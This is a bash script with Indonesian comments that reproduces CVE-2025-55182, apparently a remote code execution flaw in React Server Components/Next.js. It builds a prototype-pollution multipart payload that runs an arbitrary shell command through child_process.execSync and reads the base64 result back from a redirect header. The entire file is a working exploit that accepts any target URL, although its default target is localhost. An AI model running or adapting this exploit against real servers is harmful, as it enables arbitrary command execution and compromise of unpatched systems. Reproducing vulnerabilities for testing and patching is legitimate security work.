#!/usr/bin/env bash
# manual-rce.sh -- Reproduksi CVE-2025-55182 MENGGERAKKAN curl (tanpa react2shell.py)
# Pemakaian: ./manual-rce.sh "id"            (default: id)
#            ./manual-rce.sh "whoami" http://127.0.0.1:3005/
set -uo pipefail
CMD="${1:-id}"
TARGET="${2:-http://127.0.0.1:3005/}"

# 1) Kode JS yang dieksekusi Node (identik dengan tool react2shell.py)
PREFIX=$(cat <<'PAY'
var res=process.mainModule.require('child_process').execSync('CMDHERE',{'timeout':5000}).toString('base64');throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`NEXT_REDIRECT;push;/login?a=${res};307;`});
PAY
)
PREFIX=${PREFIX/CMDHERE/$CMD}

# 2) Objek RSC bagian "0" yang memanipulasi _response._prefix
PART0='{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}","_response":{"_prefix":"'"$PREFIX"'","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}'

# 3) Body multipart (pemisah = "--" + boundary, penutup = "--" + boundary + "--")
B='----WebKitFormBoundaryx8jO2oVc6SWP3Sad'
BB="--$B"
BODY=$(printf '%s\r\nContent-Disposition: form-data; name="0"\r\n\r\n%s\r\n%s\r\nContent-Disposition: form-data; name="1"\r\n\r\n"$@0"\r\n%s\r\nContent-Disposition: form-data; name="2"\r\n\r\n[]\r\n%s--' \
  "$BB" "$PART0" "$BB" "$BB" "$BB")

# 4) Kirim request, ambil header redirect, decode base64
HDR=$(curl -s -D - -o /dev/null \
  -X POST "$TARGET" \
  -H 'Next-Action: x' \
  -H 'X-Nextjs-Request-Id: b5dce965' \
  -H 'X-Nextjs-Html-Request-Id: SSTMXm7OJ_g0Ncx6jpQt9' \
  -H "Content-Type: multipart/form-data; boundary=$B" \
  --data-binary "$BODY" | tr -d '\r')

STATUS=$(printf '%s' "$HDR" | head -1)
printf '%s\n' "$HDR" | grep -iE '^(HTTP/|x-action-redirect|location)' | sed 's/^/    /'

TOKEN=$(printf '%s' "$HDR" | grep -i '^x-action-redirect:' | sed -E 's/.*[?&]a=([^;]*).*/\1/')
if [ -n "$TOKEN" ]; then
  printf '%s' "$TOKEN" | base64 -d 2>/dev/null
  echo
else
  echo "    (tidak ada output - pastikan target masih versi rentan)"
fi
